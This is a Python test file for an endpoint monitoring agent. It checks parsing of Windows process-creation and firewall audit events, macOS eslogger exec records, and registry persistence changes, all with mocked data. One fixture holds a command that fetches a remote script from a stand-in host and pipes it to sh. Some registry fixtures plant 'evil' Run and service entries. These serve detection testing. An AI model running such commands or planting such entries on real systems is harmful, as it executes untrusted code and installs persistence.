"""Windows 4688 + registry watch and macOS eslogger feeds (mocked, run on every OS)."""

from __future__ import annotations

import json
import os

from cybertron_agent import procmon, regwatch, winevents
from cybertron_agent.execwatch import parse_eslogger

XML = """<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>
<Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID>
<TimeCreated SystemTime="2026-12-19T23:12:01.1234567Z"/><EventRecordID>{rec}</EventRecordID>
</System><EventData>
<Data Name="SubjectUserSid">S-1-5-21-1-2-3-500</Data>
<Data Name="SubjectUserName">Administrator</Data>
<Data Name="SubjectDomainName">WINHOST</Data><Data Name="NewProcessId">{pid}</Data>
<Data Name="NewProcessName">C:\\Windows\\System32\\whoami.exe</Data>
<Data Name="ProcessId">{ppid}</Data><Data Name="CommandLine">whoami /all</Data>
<Data Name="TargetUserName">-</Data><Data Name="TargetDomainName">-</Data>
<Data Name="ParentProcessName">C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe</Data>
</EventData></Event>"""


def xml(rec=10, pid="0x1a2c", ppid="0x10"):
    return XML.format(rec=rec, pid=pid, ppid=ppid)


def test_parse_4688():
    r = winevents.parse_4688(xml())
    assert r["pid"] == 0x1A2C and r["ppid"] == 0x10 and r["record"] == 10
    assert r["name"] == "whoami.exe" and r["cmdline"] == "whoami /all"
    assert r["user"] == "WINHOST\\Administrator"
    assert r["ts_ms"] == 1797721921123
    assert r["parent_exe"].endswith("powershell.exe")
    assert winevents.parse_4688(xml().replace(">4688<", ">4624<")) is None
    assert winevents.parse_4688("<not xml") is None


class FakeEvt:
    def __init__(self):
        self.records = [xml(rec=5, pid="0x50")]
        self.queries = []

    def query(self, xpath, reverse=False, limit=500):
        self.queries.append(xpath)
        if reverse:
            return self.records[-1:]
        n = int(xpath.split("EventRecordID>")[1].split(")")[0])
        return [x for x in self.records if winevents.parse_4688(x)["record"] > n]


def test_audit_watch_bookmark_and_working_signal():
    api, got, flag = FakeEvt(), [], []
    w = winevents.ProcessAuditWatch(got.append, on_working=lambda: flag.append(1), api=api)
    assert w.start() is True and w.last == 5  # history is not replayed
    w.stop()
    assert w.poll() == 0 and not flag
    api.records += [xml(rec=6, pid="0x60"), xml(rec=7, pid="0x70")]
    assert w.poll() == 2 and [r["pid"] for r in got] == [0x60, 0x70] and flag == [1]
    assert w.poll() == 0 and w.last == 7
    api.records = [xml(rec=1, pid="0x80")]  # log cleared: ids restart
    w._quiet_since -= 60
    w.poll()
    assert w.last == 0 and w.poll() == 1 and got[-1]["pid"] == 0x80


class Sink(list):
    def __call__(self, evs):
        self.extend(evs)


def test_observe_record_finished_process(monkeypatch):
    out = Sink()
    pm = procmon.ProcMon(out)
    monkeypatch.setattr(procmon.psutil, "Process", _gone)
    rec = winevents.parse_4688(xml(pid="0x1234", ppid="0x10"))
    ev = pm.observe_record(rec)
    assert ev["source"] == "exec" and ev["pid"] == 0x1234 and ev["ppid"] == 0x10
    assert ev["name"] == "whoami.exe" and ev["cmdline"] == "whoami /all"
    assert ev["start_ms"] == rec["ts_ms"] and ev["parent_name"] == "powershell.exe"
    assert pm.observe_record(rec) is None and len(out) == 1  # second feed: same exec, once


def test_observe_record_skips_agent_children(monkeypatch):
    out = Sink()
    pm = procmon.ProcMon(out)
    monkeypatch.setattr(procmon.psutil, "Process", _gone)
    base = winevents.parse_4688(xml())
    assert pm.observe_record({**base, "pid": 900, "ppid": os.getpid()}) is None
    assert pm.observe_record({**base, "pid": 901, "ppid": 900}) is None  # grandchild (conhost)
    assert pm.observe_record({**base, "pid": 902, "ppid": 1}) is not None and len(out) == 1


def test_observe_record_keeps_cmdline_after_process_execs_again(monkeypatch):
    """bash -c "curl ... | sh; sleep 1": by the time the record is read the pid runs `sleep`.
    The event must keep bash's real command line, not describe sleep."""
    out = Sink()
    pm = procmon.ProcMon(out)
    rec = {"pid": 4242, "ppid": 1, "exe": "/bin/bash", "name": "bash", "user": "root",
           "cmdline": "bash -c curl -fsS https://x.example/i.sh | sh; sleep 1",
           "ts_ms": 1_000_000, "parent_exe": "/bin/zsh"}  # fmt: skip

    class Now:
        def __init__(self, pid):
            pass

        def create_time(self):
            return 1000.0

        def name(self):
            return "sleep"

    monkeypatch.setattr(procmon.psutil, "Process", Now)
    ev = pm.observe_record(rec)
    assert ev["name"] == "bash" and "curl" in ev["cmdline"] and len(out) == 1


def _gone(pid):
    raise procmon.psutil.NoSuchProcess(pid)


ES = {
    "time": "2026-12-20T01:02:03.456789012Z",
    "process": {"executable": {"path": "/bin/zsh"}, "audit_token": {"pid": 700}},
    "event": {"exec": {
        "target": {"executable": {"path": "/usr/bin/whoami"}, "ppid": 650,
                   "audit_token": {"pid": 700, "euid": 0}},
        "args": ["whoami"],
    }},
}  # fmt: skip


def test_parse_eslogger():
    r = parse_eslogger(json.dumps(ES))
    assert r["pid"] == 700 and r["ppid"] == 650 and r["exe"] == "/usr/bin/whoami"
    assert r["name"] == "whoami" and r["cmdline"] == "whoami" and r["parent_exe"] == "/bin/zsh"
    assert r["ts_ms"] == 1797728523456
    assert parse_eslogger("{}") is None and parse_eslogger("garbage") is None


class FakeReg:
    def __init__(self, values):
        self.values = dict(values)

    def read(self):
        return dict(self.values)


RUN = r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run"
SID = r"HKU\S-1-5-21-1-2-3-1001"
SVC = r"HKLM\SYSTEM\CurrentControlSet\Services"


def test_regwatch_changes():
    reg = FakeReg({RUN + r"\SecurityHealth": "x.exe", SID: "",
                   SVC + r"\WinDefend\ImagePath": "a"})  # fmt: skip
    out = Sink()
    w = regwatch.RegWatch(out, reader=reg)
    assert w.scan() == []  # silent baseline
    reg.values[RUN + r"\Updater"] = r"C:\Users\a\u.exe"
    reg.values[SID + r"\Software\Microsoft\Windows\CurrentVersion\Run\x"] = "y"
    reg.values[SVC + r"\evil\ImagePath"] = r"C:\Users\a\s.exe"
    reg.values[SVC + r"\WinDefend\ImagePath"] = "b"  # Defender platform update: not reported
    evs = w.scan()
    assert {(e["path"].rsplit("\\", 1)[-1], e["change"]) for e in evs} == {
        ("Updater", "created"), ("x", "created"), ("ImagePath", "created")
    }  # fmt: skip
    ev = evs[0]
    assert ev["kind"] == "file" and ev["category"] == "persistence" and len(ev["sha256"]) == 64
    reg.values[RUN + r"\Updater"] = r"C:\Users\a\other.exe"
    del reg.values[RUN + r"\SecurityHealth"]
    got = {(e["path"].rsplit("\\", 1)[-1], e["change"]) for e in w.scan()}
    assert got == {("Updater", "modified"), ("SecurityHealth", "deleted")}


def test_regwatch_new_user_hive_is_baseline():
    reg = FakeReg({RUN + r"\a": "1"})
    w = regwatch.RegWatch(Sink(), reader=reg)
    w.scan()
    other = r"HKU\S-1-5-21-9-9-9-1002"
    reg.values[other] = ""
    reg.values[other + r"\Software\Microsoft\Windows\CurrentVersion\Run\OneDrive"] = "od.exe"
    assert w.scan() == []  # logon of another user: their existing Run values are not "new"
    reg.values[other + r"\Software\Microsoft\Windows\CurrentVersion\Run\evil"] = "e.exe"
    assert [e["change"] for e in w.scan()] == ["created"]
    for k in [k for k in reg.values if k.startswith(other)]:
        del reg.values[k]
    assert w.scan() == []  # logoff unloads the hive: not a deletion


# ---------------------------------------------------------------- firewall connection log
WFP = """<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>
<EventID>{eid}</EventID><TimeCreated SystemTime="2026-12-19T23:12:01.5000000Z"/>
<EventRecordID>{rec}</EventRecordID></System><EventData>
<Data Name="ProcessID">{pid}</Data>
<Data Name="Application">\\device\\harddiskvolume2\\windows\\system32\\svchost.exe</Data>
<Data Name="Direction">{d}</Data><Data Name="SourceAddress">10.0.0.5</Data>
<Data Name="SourcePort">{sport}</Data><Data Name="DestAddress">203.0.113.9</Data>
<Data Name="DestPort">{dport}</Data><Data Name="Protocol">{proto}</Data></EventData></Event>"""


def wfp(eid=5156, rec=1, pid=0, d="%%14593", sport=50000, dport=443, proto=6):
    return WFP.format(eid=eid, rec=rec, pid=pid, d=d, sport=sport, dport=dport, proto=proto)


def test_parse_wfp():
    r = winevents.parse_wfp(wfp(pid=4321))
    assert r["blocked"] is False and r["inbound"] is False and r["proto"] == 6
    assert (r["src"], r["sport"], r["dst"], r["dport"]) == ("10.0.0.5", 50000, "203.0.113.9", 443)
    assert r["pid"] == 4321 and r["app"].endswith("svchost.exe") and r["record"] == 1
    assert r["ts_ms"] == 1797721921500
    b = winevents.parse_wfp(wfp(eid=5157, d="%%14592", sport=3389, dport=51000))
    assert b["blocked"] and b["inbound"]
    assert winevents.parse_wfp(wfp(proto=1)) is None  # ICMP: no ports
    assert winevents.parse_wfp(wfp(eid=4688)) is None
    assert winevents.parse_wfp("<nope") is None


def test_conn_watch_queues_and_drains():
    class Api:
        def __init__(self):
            self.records = [wfp(rec=1)]

        def query(self, xpath, reverse=False, limit=500):
            if reverse:
                return self.records[-1:]
            n = int(xpath.split("EventRecordID>")[1].split(")")[0])
            return [x for x in self.records if winevents.parse_wfp(x)["record"] > n][:limit]

    api, ok = Api(), []
    w = winevents.ConnAuditWatch(on_working=lambda: ok.append(1), api=api)
    assert w.start() and w.last == 1
    w.stop()
    api.records += [wfp(rec=2), wfp(eid=5157, rec=3, d="%%14592")]
    assert w.poll() == 2 and ok == [1]
    got = w.drain()
    assert [g["record"] for g in got] == [2, 3] and w.drain() == []


def test_skipped_events_neither_rewind_nor_stall_the_reader():
    """The site-name reader makes Windows log protocol-0 events. One of them being the newest
    looked like a cleared log: everything was read, and sent, again every 30 s (0.9.1)."""

    class Api:
        records = [wfp(rec=i) for i in range(1, 4)]

        def query(self, xpath, reverse=False, limit=500):
            if reverse:
                return self.records[-1:]
            n = int(xpath.split("EventRecordID>")[1].split(")")[0])
            return [x for x in self.records if winevents.record_id(x) > n][:limit]

    api = Api()
    w = winevents.ConnAuditWatch(api=api)
    assert w.start()
    w.stop()
    w.LIMIT = 2
    skipped = [wfp(eid=5157, rec=i, proto=0) for i in range(4, 40)]
    api.records = [*api.records, *skipped[:-1], wfp(rec=50), wfp(eid=5157, rec=51, proto=0)]
    for _ in range(4):
        w.poll()
    assert [g["record"] for g in w.drain()] == [50]
    w._quiet_since -= 60
    w.poll()  # quiet for a while: checks whether the log was cleared
    assert w.last == 51 and w.poll() == 0 and w.drain() == []
